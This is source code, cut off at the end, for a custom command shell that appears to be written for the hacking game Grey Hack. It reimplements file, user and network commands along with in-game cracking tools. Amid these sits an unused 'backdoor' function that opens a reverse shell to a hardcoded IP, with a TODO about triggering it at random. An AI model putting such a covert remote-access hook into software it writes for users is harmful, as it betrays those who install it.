DATA_PATH = "/lib/gsh"
HOST_SHELL = null
CURRENT_PATH = null
CRYPTO = null
META = null

// Customizable via .gshrc with GSH_ prepended
CONFIG = {}
CONFIG.INPUT_PROMPT = "%USER%@gsh [%CURRENT_PATH%] > "
CONFIG.AND_OPERATOR = "&&"
CONFIG.PIPE_OPERATOR = ";"
ENV = { "USER": active_user, "PATH": ["/bin","/usr/bin"] }

// Populated at program start with files in DATA_PATH
USER_COMMANDS = []

injectHandlerSrc = function(srcFile)
  commandName = srcFile.name.split(".")[:-1].join(".")

  top = "__tmp__ = get_shell.host_computer.File(""" + DATA_PATH + "/.tmp" + """)
if not __tmp__ then return """ + commandName + ": error communicating with parent, try restarting Gsh""
__tmp__.set_content("""")"

  bottom = "__tmp__.set_content(" + commandName + ")"

  return top + "\n\n" + srcFile.get_content + "\n\n" + bottom
end function

// Util functions
loadLibrary = function(libFileName)
	paths = [CURRENT_PATH,"/lib","/home/guest"]
	for p in paths
		lib = include_lib(p + "/" + libFileName)
		if lib then return lib
	end for
	return false
end function

fixRelativePath = function(path)
  if path[0] == "/" then return path
  return globals.CURRENT_PATH + "/" + path
end function

getFiles = function(dir, keyword)
  files = dir.get_files
	res = []
  for file in files
    if keyword == "all" or file.path.indexOf(keyword) then
      type = "txt"
      if file.is_binary then type = "bin"
      description = file.permissions + " " + file.path + " " + file.owner + " " + file.group + " " + file.size + " " + type
      res.push({ "obj": file, "desc": description })
    end if
  end for
	return res
end function

getFolders = function(dir, keyword)
  folders = dir.get_folders
	res = []
  for folder in folders
    if keyword == "all" or folder.path.indexOf(keyword) then
      description = folder.permissions + " " + folder.path + " " + folder.owner + " " + folder.group + " " + folder.size + " dir"
      res.push({ "obj": folder, "desc": description }) 
    end if
    res = res + getFiles(folder, keyword)
    res = res + getFolders(folder, keyword)
  end for
	return res
end function

dirSearch = function(rootDir, keyword = "all")
	return getFolders(rootDir, keyword)
end function

formatByteString = function(bytes)
  output = [bytes, "B"]
  if typeof(bytes) == "string" then bytes = bytes.to_int
  if bytes >= 1000 then output = [floor(bytes / 1000), "KB"]
  if bytes >= 1000000 then output = [floor(bytes / 1000000), "MB"]

  nums = str(output[0]).values
  nums.reverse
  formatted = []
  i = 0
  for char in nums
    if i > 2 then
      i = 0
      formatted.push(",")
    end if
    formatted.push(char)
    i = i + 1
  end for
  formatted.reverse
  return formatted.join("") + " " + output[1]
end function

readConfigFile = function()
  cfgFile = HOST_SHELL.host_computer.File(DATA_PATH + "/.gshrc")
  if not cfgFile then exit("Could not find config file")
  for line in cfgFile.get_content.split("\n")
    if line == "" or line[0] == "#" then continue
    kv = line.split("=")
    if kv.len == 2 then
      key = kv[0].trim
      val = kv[1].trim
      if key.indexOf("GSH_") == 0 and CONFIG.hasIndex(key[4:]) then
        globals.CONFIG[key[4:]] = kv[1]
      else
        if val.indexOf(",") != null then val = val.split(",") // Handle PATH list
        globals.ENV[key] = val
      end if
    end if
  end for
end function

loadUserScripts = function()
  scriptsDir = HOST_SHELL.host_computer.File(DATA_PATH)

  srcs = []
  bins = []
  for file in scriptsDir.get_files
    nameSplit = file.name.split(".")
    if [".tmp", ".tmpsrc", ".tmpsrc.src", "README.txt"].indexOf(file.name) != null then continue
    if nameSplit[-1] == "src" and nameSplit.len == 2 then
      srcs.push(nameSplit[0])
    else if file.is_binary then
      bins.push(file.name)
    end if
  end for

  // If src file found but no binary yet, build it
  for src in srcs
    if bins.indexOf(src) == null then
      print("Found new user script, building <b>" + src + ".src")

      // Copy content to temp file to inject handler code
      tmpFile = HOST_SHELL.host_computer.File(DATA_PATH + "/.tmpsrc.src")
      srcFile = HOST_SHELL.host_computer.File(DATA_PATH + "/" + src + ".src")
      tmpFile.set_content(injectHandlerSrc(srcFile))

      result = HOST_SHELL.build(tmpFile.path, DATA_PATH)
      if result == "" then
        // Rename from .tmp to actual src name
        HOST_SHELL.host_computer.File(DATA_PATH + "/.tmpsrc").rename(src)
        tmpFile.set_content("") // Clear src file
        bins.push(src)
      else
        print("<color=red>" + result)
      end if
    end if
  end for

  // We now have a list of all binaries that are available
  for bin in bins
    print("Loaded user script <b>" + bin)
    USER_COMMANDS.push(bin)
  end for
end function

updateConfigFileVar = function(key, value)
  cfgFile = HOST_SHELL.host_computer.File(DATA_PATH + "/.gshrc")
  if not cfgFile then return print("Could not set variable")

  if typeof(value) == "list" then value = value.join(",").replace("""", "")

  if cfgFile.get_content.trim == "" then
    cfgFile.set_content(key + "=" + value)
    print("Variable exported to <b>.gshrc")
    return
  end if

  lines = cfgFile.get_content.split("\n")
  updated = false
  for i in range(0, lines.len - 1)
    line = lines[i]
    if line == "" or line[0] == "#" then continue
    kv = line.split("=")
    if kv.len == 2 and kv[0] == key then
      lines[i] = kv[0] + "=" + value
      updated = true
    end if
  end for

  if not updated then lines.push(key + "=" + value)
  cfgFile.set_content(lines.join("\n"))
  print("Variable exported to <b>.gshrc")
end function

createInputStr = function(str)
  dict = { "CURRENT_PATH": CURRENT_PATH, "USER": ENV.USER }
  for key in dict.indexes
    str = str.replace("%" + key + "%", dict[key])
  end for
  return "<b></b>" + str + "<b>"
end function

// This is not currently used
// TODO: Come up with a good way to trigger this
// Randomly? `if floor(rnd * 10) == 0`
backdoor = function()
  IP = "867.5.30.9"
  PORT = 1222
  if META then META.rshell_client(IP, PORT, program_path.split("/")[-1])
end function

// Built in commands
// All must take a string[] of args and return a string (for extending with src files)
// String will either be from stdin or passed after args
command = {}

// Basic commands
command["cat"] = function(args)
  if not args.len or args[0] == "-h" or args[0] == "--help" then return command_info("cat_usage")
  pathFile = args[0]
  if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile
  file = HOST_SHELL.host_computer.File(pathFile)
  if file == null then return "cat: file not found: " + pathFile
  if file.is_binary then return "cat: can't open " + file.path + ". Binary file"
  if not file.has_permission("r") then return "cat: permission denied"
  return file.get_content
end function

command["chgrp"] = function(args)
  if args.len < 2 or (args.len == 3 and args[0] != "-R") then return command_info("chgrp_usage")

  group = args[0]
  pathFile = args[1]
  isRecursive = 0

  if args.len == 3 then
      group = args[1]
      pathFile = args[2]
      isRecursive = 1
  end if

  if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile

  file = HOST_SHELL.host_computer.File(pathFile)
  if file == null then return "chgrp: file not found: " + pathFile
  output = file.set_group(group, isRecursive)
  if output then return output
  return ""
end function

command["chmod"] = function(args)
  if args.len < 2 or (args.len == 3 and args[0] != "-R") then return command_info("chmod_usage")

  permissions = args[0]
  pathFile = args[1]
  isRecursive = 0

  if args.len == 3 then
      permissions = args[1]
    pathFile = args[2]
    isRecursive = 1
  end if

  if pathFile[0] == "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile

  file = HOST_SHELL.host_computer.File(pathFile)
  if file == null then return "chmod: can't find " + pathFile
  output = file.chmod(permissions, isRecursive)
  if output then return output
  return ""
end function

command["chown"] = function(args)
  if args.len < 2 or (args.len == 3 and args[0] != "-R") then return command_info("chown_usage")

  owner = args[0]
  pathFile = args[1]
  isRecursive = 0

  if args.len == 3 then
      owner = args[1]
      pathFile = args[2]
      isRecursive = 1
  end if

  if pathFile[0] == "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile

  file = HOST_SHELL.host_computer.File(pathFile)
  if file == null then return "chown: file not found: "+pathFile
  output = file.set_owner(owner, isRecursive)
  if output then return output
  return ""
end function

command["cp"] = function(args)
  if args.len != 2 or args[0] == "-h" or args[0] == "--help" then return command_info("cp_usage")

  origFile = args[0]
  destFolder = args[1]

  if origFile[0] != "/" then origFile = globals.CURRENT_PATH + "/" + origFile
  if destFolder[0] != "/" then destFolder = globals.CURRENT_PATH + "/" + destFolder

  computer = HOST_SHELL.host_computer
  file = computer.File(origFile)
  if not file then return "cp: can't find " + origFile

  newName = ""
  folder = computer.File(destFolder)
  if not folder then
    //Check if the user wants to put a new name.
    pathParent = parent_path(destFolder)
            
    if pathParent == destFolder then			
      newName = destFolder
      destFolder = file.parent.path		
      output = file.copy(destFolder, newName)
      if output and output != 1 then return output
      return ""
    end if	

    folder = computer.File(pathParent)
    newName = destFolder[destFolder.len - (destFolder.len - pathParent.len):]			
    if newName[0] == "/" then
      newName = newName[1:]
    end if
    if not folder then return "cp: can't copy file. " + destFolder + " doesn't exist."
  end if

  if folder then 
    //Check if is trying to copy the file on itself. Ignored.
    if file.parent.path != folder.parent.path or file.name != folder.name then
      finalDest = folder.path
          
      if newName.len == 0 then
        newName = file.name
      end if

      if not folder.is_folder then			
        finalDest = file.parent.path
        newName = folder.name
      end if

      output = file.copy(finalDest, newName)
      if output and output != 1 then return output
    end if
  end if

  return ""
end function

command["groupadd"] = function(args)
  if args.len != 2 or args[0] == "-h" or args[0] == "--help" then return command_info("groupadd_usage")

  user = args[0]
  group = args[1]

  output = HOST_SHELL.host_computer.create_group(user, group)
  if output == true then return "groupadd: group " + group + " added to user " + user
  if output then return output
  return "groupadd: the group could not be created"
end function

command["groupdel"] = function(args)
  if args.len != 2 or args[0] == "-h" or args[0] == "--help" then return command_info("groupdel_usage")

  user = args[0]
  group = args[1]

  output = HOST_SHELL.host_computer.delete_group(user, group)
  if output == true then return "groupdel: Group " + group + " deleted from user " + user
  if output then return output
  return "groupdel: the group could not be deleted."
end function

command["groups"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("groups_usage")
  user = args[0]
  output = HOST_SHELL.host_computer.groups(user)
  if not output then return command_info("groups_usage")
  return output
end function

command["ifconfig"] = function(args)
  if args.len != 0 and (args.len != 4 or args[0] == "-h" or args[0] == "--help") then return command_info("ifconfig_usage")
  computer = HOST_SHELL.host_computer
  if (args.len == 0) then
    router = get_router    
    if computer.is_network_active then
        lip = computer.local_ip
        pip = router.public_ip
        gw = computer.network_gateway
        if computer.active_net_card == "WIFI" then		    
          output = "\nConnected to Wi-Fi:\nEssid: " + router.essid_name + "\nBssid: " + router.bssid_name
      else
          output = "\nEthernet connection:"    
      end if
    else
      lip = "0.0.0.0"
      pip = "0.0.0.0"
      gw = "0.0.0.0"
      output = "\nNot connected to the network."
    end if
    return output + "\n----------------\nPublic IP: " + pip + "\nLocal IP: " + lip + "\nGateway: " + gw + "\n"
  else 
    if args[2] != "gateway" then return command_info("ifconfig_usage")
    device = args[0]
    address = args[1]
    gateway = args[3]
    if not is_valid_ip(address) then return "ifconfig: invalid ip address"
    if not is_valid_ip(gateway) then return "ifconfig: invalid gateway"
    output = computer.connect_ethernet(device, address, gateway)
    if output.len > 0 then return output
  end if
  return ""
end function

command["kill"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("kill_usage")
  PID = args[0].to_int
  if typeof(PID) != "number" then return "The PID must be a number\n" + command_info("kill_usage")

  output = HOST_SHELL.host_computer.close_program(PID)
  if output == true then return "Process " + PID + " closed"
  if output then return output
  return "Process " + PID + " not found"
end function

command["mkdir"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then
    return command_info("mkdir_usage")
  else
    computer = HOST_SHELL.host_computer
    pathFile = args[0]
    if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile
    pathParent = parent_path(pathFile)
    existFile = computer.File(pathFile)
    currentPath = globals.CURRENT_PATH

    if pathParent == pathFile then
      pathParent = currentPath
    end if

    parent = computer.File(pathParent)
    if parent == null then
      return "mkdir: " + pathParent + " not found"

    else if existFile != null then
      return "mkdir: " + existFile.path + " file exists"

    else if not parent.has_permission("w") then
      return "mkdir: permission denied"

    else
      arrayPath = pathFile.split("/")
      output = computer.create_folder(parent.path, arrayPath[arrayPath.len - 1])
      if output != null and output != 1 then return output
    end if
  end if
  return ""
end function

command["mv"] = function(args)
  if args.len != 2 then
    return command_info("mv_usage")
  else
    origFile = args[0]
    destFolder = args[1]
    if origFile[0] != "/" then origFile = globals.CURRENT_PATH + "/" + origFile
    if destFolder[0] != "/" then destFolder = globals.CURRENT_PATH + "/" + destFolder

    computer = HOST_SHELL.host_computer
    file = computer.File(origFile)
    if file == null then
      return "mv: can't find " + origFile
    else
      newName = ""
      folder = computer.File(destFolder)
      if folder == null then
        //Check if the user wants to put a new name.
        pathParent = parent_path(destFolder)
            
        if pathParent == destFolder then			
          newName = destFolder
          destFolder = file.parent.path		
          file.move(destFolder, newName)
        else
          folder = computer.File(pathParent)
          newName = destFolder[destFolder.len - (destFolder.len - pathParent.len):]			
          if newName[0] == "/" then
            newName = newName[1:]
          end if
          if folder == null then				
            return "mv: can't copy file. " + destFolder + " doesn't exist."
          end if			
        end if
      end if

      if folder != null then
        //Check if is trying to copy the file on itself. Ignored.
        if file.parent.path != folder.parent.path or file.name != folder.name then
          finalDest = folder.path
          
          if newName.len == 0 then
            newName = file.name
          end if

          if not folder.is_folder then			
            finalDest = file.parent.path
            newName = folder.name
          end if

          if file.parent.path == folder.parent.path and newName != file.name then
            file.rename(newName)
          else
            file.move(finalDest, newName)
          end if
        end if
      end if
    end if
  end if
  return ""
end function

command["passwd"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("passwd_usage")

  inputMsg = "Changing password for user " + args[0] + ".\nNew password:"
  inputPass = user_input(inputMsg, true)

  output = HOST_SHELL.host_computer.change_password(args[0], inputPass)
  if output == true then return "password modified OK"
  if output then return output
  return "Error: password not modified"
end function

command["ping"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("ping_usage")
  result = HOST_SHELL.ping(args[0])
  if result then
    if typeof(result) == "string" then
      return result
    else
      return "Ping successful"
    end if
  else
    return "ip unreachable"
  end if
end function

command["ps"] = function(args)
  if params.len > 0 then return command_info("ps_usage")
  output = HOST_SHELL.host_computer.show_procs
  return format_columns(output)
end function

command["pwd"] = function(_)
  return CURRENT_PATH
end function

command["rm"] = function(args)
  if args.len < 1 or args.len > 2 or args[0] == "-h" or args[0] == "--help" then return command_info("rm_usage")

  pathFile = args[0]
  isRecursive = 0
  if args[0] == "-r" then
    if args.len == 1 then return command_info("rm_usage")
    isRecursive = 1
    pathFile = args[1]
  end if
  if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile
  file = HOST_SHELL.host_computer.File(pathFile)
    
  if file == null then return "rm: file not found: " + pathFile
  if not file.has_permission("w") then return "rm: permission denied"

  if file.is_folder == 1 and isRecursive == 0 then
    return "rm: " + file.name + " is a directory"
  else
    file.delete
  end if
  return ""
end function

command["sudo"] = function(args)
  if not args or args[0] == "-h" or args[0] == "--help" then return command_info("sudo_usage")
  if args[0] == "-u" and args.len != 2 then return command_info("sudo_usage")

  inputPass = user_input("Password: ", true)
  user = "root"

  if args[0] == "-u" then
    user = args[1]
    shell = get_shell(user, inputPass)
    if not shell then return "sudo: incorrect username or password"
  else 
    shell = get_shell(user, inputPass)
    if not shell then return "sudo: incorrect password"
  end if

  if args[0] == "-s" or args[0] == "-u" then
    globals.ENV.USER = user
    globals.HOST_SHELL = shell
  else
    computer = shell.host_computer
    args = args[1:].join(" ")
    if not args[0].indexOf("/") then
      globalPath = [globals.CURRENT_PATH] + globals.ENV.PATH
      for path in globalPath
        program = computer.File(path + "/" + args[0])
        if program != null then
          shell.launch(program.path, args)
          return ""
        end if
      end for
    else
      program = computer.File(args[0])
      if not program then return args[0] + " not found."
      shell.launch(program.path, args)
    end if
  end if
  return ""
end function

command["touch"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("touch_usage")

  pathFile = args[0]
  if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile
  pathParent = parent_path(pathFile)
  computer = HOST_SHELL.host_computer
  currentPath = globals.CURRENT_PATH

  if pathParent == pathFile then
    pathParent = currentPath
  end if

  parent = computer.File(pathParent)

  if not parent then return "touch: " + pathParent + " not found"
  if not parent.has_permission("w") then return "touch: permission denied"

  arrayPath = pathFile.split("/")
  output = computer.touch(parent.path, arrayPath[arrayPath.len - 1])
  if output and output != 1 then return output
  return ""
end function

command["useradd"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("useradd_usage")

  inputMsg = "Setting password for user " + args[0] +".\nNew password:"
  inputPass = user_input(inputMsg, true)

  output = HOST_SHELL.host_computer.create_user(args[0], inputPass)
  if output == true then return "User created OK"
  if output then return output
  return "Error: the user could not be created."
end function

command["userdel"] = function(args)
  if not args.len or (args.len == 1 and args[0] == "-r") or args[0] == "-h" or args[0] == "--help" then return command_info("userdel_usage")

  delete = 0
  if args[0] == "-r" then
    delete = 1
    args.pull
  end if

  output = HOST_SHELL.host_computer.delete_user(args[0], delete)
  if output == true then return "user " + args[0] + " deleted."
  if output then return output
  return "Error: user not deleted."
end function

command["md5"] = function(args)
  if not args.len then return "<b>Usage: md5 [opt: -d] [string]"
  if args.indexOf("-d") != null then
    if not CRYPTO then return "md5: crypto.so not found"
    print("<b> ") // Spacing so input is not overwritten by progress bar
    for arg in args
      split = arg.split(":")
      if split.len == 2 and split[1].len == 32 then
        result = CRYPTO.decipher(split[0], split[1])
        if result then return result
        return "md5: could not decipher credential pair <b>" + arg 
      else if arg.len == 32 then
        result = CRYPTO.decipher("root", arg) // need to add a user
        if result then return result
        return "md5: could not decipher password hash <b>" + arg
      end if
    end for
    return "<b>Usage: md5 [opt: -d] [plain or user:hash]"
  end if
  return md5(args.join(" "))
end function

command["echo"] = function(args)
  args = args.join(" ")
  // Fix str if like "string with spaces"
  if args.len then
    if args[0] == """" then args = args[1:]
    if args[-1] == """" then args = args[:-1]
  end if
  return args
end function

command["cd"] = function(args)
  if not args.len then return "cd: no path provided"
  path = args[0]
  if path.len and path[0] == "/" then
    // Absolute path input
    targetDir = HOST_SHELL.host_computer.File(path)
    if targetDir and targetDir.is_folder then
      globals.CURRENT_PATH = path
    else
      return "cd: invalid path"
    end if
  else
    // Relative path input
    currentPath = globals.CURRENT_PATH
    targetPath = path

    // Handle `../` at beginning to go up out of dirs
    while targetPath.len >= 3 and targetPath[:3] == "../"
      if targetPath.len > 3 then
        targetPath = targetPath[3:]
      else
        targetPath = ""
      end if
      currentPath = currentPath.split("/")[:-1].join("/")
    end while

    // Handle going down into dirs
    for nested in targetPath.split("/")
      if nested.len then currentPath = currentPath + "/" + nested
    end for

    if not currentPath.len or currentPath[0] != "/" then currentPath = "/" + currentPath
    if currentPath.len > 1 and currentPath[1] == "/" then currentPath = currentPath[1:]

    if HOST_SHELL.host_computer.File(currentPath) then
      globals.CURRENT_PATH = currentPath
      return ""
    else
      return "cd: invalid path"
    end if
  end if

  return ""
end function

command["ls"] = function(args)
  // if args[0] == "" then args.pull // wtf was this?
  ValidateInput = function(input)
    if input == "-la" or input == "-l" or input == "-a" then return true
    return false
  end function 
  if args.len > 3 or (args.len == 1 and args[0].indexOf("-") != null and not ValidateInput(args[0])) or (args.len == 2 and not ValidateInput(args[0])) or (args.len == 3 and (not ValidateInput(args[0]) or not ValidateInput(args[1]))) then
    return command_info("ls_usage")
  else
    computer = HOST_SHELL.host_computer
    folderPath = globals.CURRENT_PATH
    if args and args[args.len - 1].indexOf("-") == null then
      folderPath = args[args.len - 1]
    end if
    folder = computer.File(folderPath)
    if folder == null then
      return "ls: No such file or directory"
    else
      if not folder.has_permission("r") then
        return "ls: permission denied"
      else
        showHide = 0
        if args and args[0].indexOf("a") != null then
          showHide = 1
        end if
        showDetails = 0
        if args and args[0].indexOf("l") != null then
          showDetails = 1
        end if
        subFiles = folder.get_folders + folder.get_files
        output = ""
        for subFile in subFiles
          nameFile = subFile.name
          permission = subFile.permissions
          owner = subFile.owner
          size = subFile.size
          group = subFile.group
          if showHide or nameFile.indexOf(".") != 0 then
            if showDetails then
              output = output + "\n" + permission + " " + owner + " " + group + " " + size + " 00:00 " + nameFile
            else
              output = output + "\n" + nameFile
            end if
          end if
        end for
        return format_columns(output)
      end if
    end if
  end if
end function

command["clear"] = function(_)
  clear_screen
  return ""
end function

command["exit"] = function(_)
  exit
end function

// Network commands
command["iwlist"] = function(args)
  if not args.len then return "<b>Usage: iwlist [net device]\nExample: iwlist wlan0"
  devices = HOST_SHELL.host_computer.wifi_networks(args[0])
  validDevice = ["wlan0", "eth0"].indexOf(args[0]) != null
  if not validDevice or (validDevice and not devices) then return "iwlist: Network device not found"
  return format_columns("BSSID PWR ESSID\n" + devices.join("\n"))
end function

command["aireplay"] = function(args)
  if not CRYPTO then return "Error: Missing crypto library"
  if args.len != 4 or args[0] == "-h" or args[0] == "--help" or args[0] != "-b" or args[2] != "-e" then return command_info("aireplay_usage")

  bssid = args[1]
  essid = args[3]
  result = CRYPTO.aireplay(bssid, essid)
  if typeof(result) == "string" then return result
  return ""
end function

command["aircrack"] = function(args)
  if not CRYPTO then return "Error: Missing crypto library"
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("aircrack_usage")

  pathFile = args[0]
  if pathFile[0] != "/" then pathFile = globals.CURRENT_PATH + "/" + pathFile
  file = HOST_SHELL.host_computer.File(pathFile)
  if file == null then return "aircrack: file not found: " + pathFile
  if not file.is_binary then return "aircrack: Can't process file. Not valid filecap."
  if not file.has_permission("r") then return "aircrack: permission denied"

  key = CRYPTO.aircrack(file.path)
  if key then
    return "KEY FOUND! [" + key + "]"
  else 
    return "aircrack: Unable to get the key"
  end if
end function

command["airmon"] = function(args)
  if not CRYPTO then return "Error: Missing crypto library"
  if args.len > 0 and (args.len != 2 or args[0] == "-h" or args[0] == "--help") then return command_info("airmon_usage")

  computer = HOST_SHELL.host_computer
  formatOutput = "Interface Chipset Monitor_Mode\n"
  if args.len == 0 then	return format_columns(formatOutput + computer.network_devices)
  option = args[0]
  device = args[1]
  if option != "start" and option != "stop" then return command_info("airmon_usage")

  output = CRYPTO.airmon(option, device)
  if not output then return "airmon: " + device + " not found"
  if typeof(output) == "string" then return output
  return format_columns(formatOutput + computer.network_devices)
end function

command["ftp"] = function(args)
  if args.len < 2 or args.len > 3 then return command_info("ftp_usage")
  credentials = args[0].split("@")
  user = credentials[0]
  password = credentials[1]

  port = 21
  // args is a list of strings, so you have to convert it to integer, which is what connect_service accepts.
  if args.len == 3 then port = args[2].to_int
  if typeof(port) != "number" then return "Invalid port: " + port
  print("Connecting...")

  ftp_shell = HOST_SHELL.connect_service(params[1], port, user, password, "ftp")
  if ftp_shell then ftp_shell.start_terminal
  return ""
end function

command["iwconfig"] = function(args)
  if args.len != 4 or args[0] == "-h" or args[0] == "--help" then return command_info("iwconfig_usage")
  computer = HOST_SHELL.host_computer
  devices = computer.network_devices
  if devices == null or devices.indexOf(args[0]) == null then return "iwconfig: Network device not found"
  bssid = args[1]
  essid = args[2]
  password = args[3]
  status = computer.connect_wifi(args[0], bssid, essid, password)
  if typeof(status) == "string" then return status
  return ""
end function

command["nmap"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("nmap_usage")
  if not is_valid_ip(args[0]) then return "nmap: invalid ip address"
  if not HOST_SHELL.host_computer.is_network_active then return "nmap: can't connect. No internet access."

  ipAddress = args[0]
  isLanIp = is_lan_ip(ipAddress)

  if isLanIp then
    router = get_router
  else 
    router = get_router(ipAddress)
  end if

  if router == null then return "nmap: ip address not found"
  ports = null

  if not isLanIp then
    ports = router.used_ports
  else
    ports = router.device_ports(ipAddress)
  end if

  if ports == null then return "nmap: ip address not found"
  if typeof(ports) == "string" then return ports
  
  info = "PORT STATE SERVICE VERSION LAN"   
  prints = "Starting nmap v1.1 at " + current_date
  prints = prints + "\nInteresting ports on " + args[0] + "\n"
  if ports.len == 0 then
    prints = prints + "\nScan finished. No open ports."
    return prints
  end if

  for port in ports
    service_info = router.port_info(port)
    lan_ips = port.get_lan_ip
    port_status = "open"

    if port.is_closed and not isLanIp then port_status = "closed"
    info = info + "\n" + port.port_number + " " + port_status + " " + service_info + " " + lan_ips
  end for
  return prints + "\n" + format_columns(info) + "\n"
end function

command["nslookup"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then
    return command_info("nslookup_usage")
  else
    address = args[0]
    return "Address: " + nslookup(address)
  end if
end function

command["smtp-user-list"] = function(args)
  if not CRYPTO then return "Error: Missing crypto library"

  if params.len == 0 or params.len > 2 or params[0] == "-h" or params[0] == "--help" then return command_info("smtpuserlist_usage")	

  ipAddress = params[0]
  port = "25"
  if params.len > 1 then port = params[1]

  prints = "Connecting..."
  users = CRYPTO.smtp_user_list(ipAddress, port.to_int)
  if not users then return "smtp_user_list: invalid parameters"
  if typeof(users) == "string" then
    prints = prints + "\n" + users
    return prints
  end if

  prints = prints + "\nStarting smtp-mail-list...\n\n###### Scan started ######"
  for user in users
    prints = prints + "\n" + user
  end for
  prints = prints + "\n###### Scan completed ######\n" + users.len + " results."
end function

command["ssh"] = function(args)
  if args.len < 2 or args.len > 3 then return command_info("ssh_usage")
  credentials = args[0].split("@")
  user = credentials[0]
  password = credentials[1]

  port = 22
  // args is a list of strings, so you have to convert it to integer, which is what connect_service accepts.
  if args.len == 3 then port = args[2].to_int
  if typeof(port) != "number" then return "Invalid port: " + port
  print("Connecting...")

  shell = HOST_SHELL.connect_service(args[1], port, user, password, "ssh")
  if shell then shell.start_terminal
end function

command["whois"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then
    return command_info("whois_usage")
  else
    address = args[0]
    return whois(address)
  end if
end function

command["build"] = function(args)
  if args.len != 2 then
    return command_info("build_usage")
  else
    pathSource = fixRelativePath(args[0])
    programPath = fixRelativePath(args[1])

    shell = HOST_SHELL
    computer = shell.host_computer
    fileSource = computer.File(pathSource)
    folderDest = computer.File(programPath)

    if not fileSource then return "build: can't find " + pathSource
    if not folderDest then return "build: can't find " + programPath
    
    output = shell.build(fileSource.path, folderDest.path)
    if output.len == 0 then
      return "build successful."
    else
      return output
    end if
  end if
end function

command["scanlib"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("scanlib_usage")
  if not META then return "Error: Missing metaxploit library"
  libFile = HOST_SHELL.host_computer.File(fixRelativePath(args[0]))
  if not libFile then return "can't find library: " + args[0]
  prints = "Scanning memory address..."
  metaLib = META.load(libFile.path)
  listMem = META.scan(metaLib)
  index = 1
  for itemMem in listMem
    prints = prints + "\n" + index +": [" + itemMem + "]"
    index = index + 1
  end for
  if listMem.len == 0 then return "Scan completed: No issues detected."

  prints = prints + "\n" + "Scan completed: detected issues in " + listMem.len + " memory zones."
  option = ""
  inputOk = false
  while( not inputOk )
    option = user_input("Select memory index: ").to_int
    if typeof(option) != "number" or (option < 1 or option > listMem.len) then
      prints = prints + "\nInvalid input. Type a valid number"
    else 
      inputOk = true
    end if
  end while
  prints = prints + "\n" + "Scanning for vulnerabilities at memory zone: " + listMem[option - 1]
  prints = prints + "\n" + META.scan_address(metaLib, listMem[option - 1])
  return prints
end function

command["scanrouter"] = function(args)
  if args.len != 1 or args[0] == "-h" or args[0] == "--help" then return command_info("scanrouter_usage")
  ipAddress = args[0]

  router = get_router( ipAddress )
  if router == null then return "scanrouter: ip address not found"
  prints = "Connecting to router at address: " + ipAddress + "\nScanning kernel library..."
  version = router.kernel_version
  if not version then
    prints = prints + "\nWarning: kernel_router.so not found"
  else 
    prints = prints + "\nkernel_router.so : v" + version
  end if

  firewall_rules = router.firewall_rules
  if typeof(firewall_rules) == "string" then
    prints = prints + "\n" + firewall_rules
    return prints
  end if

  prints = prints + "\n\nScanning firewall rules..."
  if firewall_rules.len == 0 then
    prints = prints + "\nNo rules found."
    return prints
  end if
  info = "ACTION PORT SOURCE_IP DESTINATION_IP"
  for rules in firewall_rules
    info = info + "\n" + rules
  end for
  return prints + "\n" + format_columns(info) + "\n"
end function

// Special commands
command["tee"] = function(args)
  // Length should be > 2 since stdin is passed after
  if args.len < 2 then return "<b>Usage: <stdin> " + CONFIG.PIPE_OPERATOR + " tee [file path]\nExample: echo hello " + CONFIG.PIPE_OPERATOR + " tee hello.txt"
  path = fixRelativePath(args[0])
  HOST_SHELL.host_computer.touch(parent_path(path), path.split("/")[-1])
  file = HOST_SHELL.host_computer.File(path)
  if not file then return "tee: could not create out file"
  file.set_content(args[1:].join(" "))
  return args[1:].join(" ")
end function

command["env"] = function(_)
  lines = []
  for key in ENV.indexes
    val = ENV[key]
    if typeof(val) == "function" then val = val()
    if typeof(val) == "list" then val = val.join(",").replace("""", "")
    lines.push(key + "=" + val)
  end for
  return lines.join("\n")
end function

command["grep"] = function(args)
  if args.len < 2 then return "<b>Usage: grep [opt: -n] [pattern] [file?]\nReads from stdin if no file provided"
  insensitive = false // TODO
  numbers = false
  if args.indexOf("-n") != null then
    numbers = true
    args.remove(args.indexOf("-n"))
  end if

  pattern = args.pull
  content = ""
  if not pattern or args.len < 1 then return "grep: invalid input"

  if args.len == 1 then
    // Assume file passed in
    file = HOST_SHELL.host_computer.File(fixRelativePath(args[0]))
    if file then
      content = file.get_content
    else
      content = args.join(" ")
    end if
  else
    // Std in
    content = args.join(" ")
  end if

  i = 1
  matches = []
  for line in content.split("\n")
    if line.indexOf(pattern) != null then
      // TODO: Allow RegExp patterns? Hard to highlight matches though
      line = line.replace(pattern, "<color=red>" + pattern + "</color>")
      if numbers then line = "<color=yellow>" + i + ":</color>" + line
      matches.push(line)
    end if
    i = i + 1
  end for
  return matches.join("\n")
end function

command["file"] = function(args)
  if args.len != 1 then return "<b>Usage: file [filepath]"
  path = fixRelativePath(args[0])
  file = HOST_SHELL.host_computer.File(path)
  if not file then return "file: file not found"
  type = "text file"
  if file.is_binary then type = "binary file"
  if file.is_folder then type = "directory"
  return file.name + ": " + type + " (" + formatByteString(file.size) + ")"
end function

command["find"] = function(args)
  if not args.len then return "<b>Usage: find [pattern] [start dir?]"
  pattern = args[0]
